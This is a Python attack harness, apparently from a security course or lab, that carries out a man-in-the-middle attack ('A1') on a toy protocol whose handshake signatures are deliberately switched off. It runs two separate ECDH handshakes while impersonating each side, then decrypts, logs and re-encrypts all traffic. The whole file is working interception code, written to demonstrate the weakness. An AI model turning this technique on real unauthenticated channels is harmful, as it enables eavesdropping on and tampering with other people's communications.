
"""Mallory attack harness: A1 man-in-the-middle demonstration."""

import argparse
import json
import socket
import threading

from cryptography.hazmat.primitives.asymmetric import ec

from . import channel
from .config import (
    HOST,
    SERVER_PORT,
    MALLORY_PORT,
    PUBLIC_DIR,
    WEAKNESS_NAMES,
    validate_group,
)
from .logging_utils import get_logger


def forward_messages(source, destination, direction, log):
    """Decrypt, log and re-encrypt messages between the two connections."""
    try:
        while True:
            message = source.recv()
            if message is None:
                break

            log.info("INTERCEPTED %s: %s", direction, json.dumps(message))
            destination.send(message)

    except Exception as exc:
        log.info("%s forwarding stopped: %s", direction, exc)
    finally:
        try:
            destination.sock.shutdown(socket.SHUT_WR)
        except OSError:
            pass


def handle_member(member_sock, address, host, server_port, weak, log):
    server_sock = None
    member_leg = None
    server_leg = None

    try:
        member_sock.settimeout(10)
        log.info("Member connected from %s:%d", address[0], address[1])

        # Connect to the real server.
        server_sock = socket.create_connection((host, server_port), timeout=10)
        server_sock.settimeout(10)

        # Read the real member's first handshake message.
        member_hello = channel.recv_json(member_sock)
        if not isinstance(member_hello, dict):
            raise ConnectionError("Invalid member handshake")

        member_cert = member_hello["cert"]
        member_name = member_cert["name"]
        X_member = member_hello["X"]

        log.info("Intercepted member certificate and X.")

        # Load the real server certificate. The member will still verify it.
        server_cert = json.loads(
            (PUBLIC_DIR / "server.cert.json").read_text(encoding="utf-8")
        )

        # HANDSHAKE 1: Mallory pretends to be the server.
        mallory_server_key = channel.generate_p256_keypair()
        Y_fake = channel._public_point_hex(mallory_server_key)

        channel.send_json(
            member_sock,
            {"cert": server_cert, "Y": Y_fake, "sig": None},
        )

        # The member's final signature is None in unsigned-handshake mode.
        member_final = channel.recv_json(member_sock)
        if not isinstance(member_final, dict):
            raise ConnectionError(
                "Member rejected Mallory's fake server handshake"
            )

        # Derive the member-side session keys.
        member_point = channel._load_point(X_member)
        member_secret = mallory_server_key.exchange(
            ec.ECDH(), member_point
        )

        member_to_server, server_to_member = (
            channel.derive_directional_keys(
                member_secret, member_name, X_member, Y_fake
            )
        )

        member_leg = channel.SecureConnection(
            member_sock,
            channel.SecureChannel(
                server_to_member,
                member_to_server,
            ),
            member_name,
            member_cert,
            weak,
        )

        # HANDSHAKE 2: Mallory pretends to be the member.
        mallory_client_key = channel.generate_p256_keypair()
        X_fake = channel._public_point_hex(mallory_client_key)

        channel.send_json(
            server_sock,
            {"cert": member_cert, "X": X_fake},
        )

        server_hello = channel.recv_json(server_sock)
        if not isinstance(server_hello, dict):
            raise ConnectionError("Invalid server handshake response")

        Y_server = server_hello["Y"]
        server_point = channel._load_point(Y_server)

        # Complete the server handshake without a member signature.
        channel.send_json(server_sock, {"sig": None})

        # Derive the separate server-side session keys.
        server_secret = mallory_client_key.exchange(
            ec.ECDH(), server_point
        )

        member_to_server_2, server_to_member_2 = (
            channel.derive_directional_keys(
                server_secret, member_name, X_fake, Y_server
            )
        )

        server_leg = channel.SecureConnection(
            server_sock,
            channel.SecureChannel(
                member_to_server_2,
                server_to_member_2,
            ),
            "server",
            server_hello["cert"],
            weak,
        )

        member_sock.settimeout(None)
        server_sock.settimeout(None)

        log.info("A1 SUCCESS: two independent handshakes established.")
        log.info("Mallory can read and forward application messages.")

        # Forward in both directions, decrypting and re-encrypting.
        t1 = threading.Thread(
            target=forward_messages,
            args=(member_leg, server_leg, "MEMBER -> SERVER", log),
            daemon=True,
        )
        t2 = threading.Thread(
            target=forward_messages,
            args=(server_leg, member_leg, "SERVER -> MEMBER", log),
            daemon=True,
        )

        t1.start()
        t2.start()
        t1.join()
        t2.join()

    except Exception as exc:
        log.info("A1 connection failed or was blocked: %s", exc)

    finally:
        for connection in (member_sock, server_sock):
            if connection is not None:
                try:
                    connection.close()
                except OSError:
                    pass


def run_a1(host, server_port, listen_port, weak, log):
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as listener:
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind((host, listen_port))
        listener.listen()

        log.info("Mallory listening on %s:%d", host, listen_port)
        log.info("Forwarding to server %s:%d", host, server_port)

        while True:
            member_sock, address = listener.accept()
            threading.Thread(
                target=handle_member,
                args=(
                    member_sock,
                    address,
                    host,
                    server_port,
                    weak,
                    log,
                ),
                daemon=True,
            ).start()


def main():
    parser = argparse.ArgumentParser(
        description="Treasury attack harness"
    )
    parser.add_argument(
        "--attack",
        required=True,
        choices=["A1", "A2", "A3", "A4", "A5", "A6", "A7"],
    )
    parser.add_argument(
        "--weak",
        action="append",
        required=True,
        choices=sorted(WEAKNESS_NAMES),
        help="Repeat for multiple weaknesses.",
    )
    parser.add_argument("--host", default=HOST)
    parser.add_argument("--server-port", type=int, default=SERVER_PORT)
    parser.add_argument("--listen-port", type=int, default=MALLORY_PORT)

    args = parser.parse_args()
    validate_group()

    weak = frozenset(args.weak)
    log = get_logger("mallory")

    if args.attack == "A1":
        if "unsigned-handshake" not in weak:
            parser.error("A1 requires --weak unsigned-handshake")

        run_a1(
            args.host,
            args.server_port,
            args.listen_port,
            weak,
            log,
        )
    else:
        log.error(
            "Attack %s is not implemented in this Mallory module yet.",
            args.attack,
        )


if __name__ == "__main__":
    main()
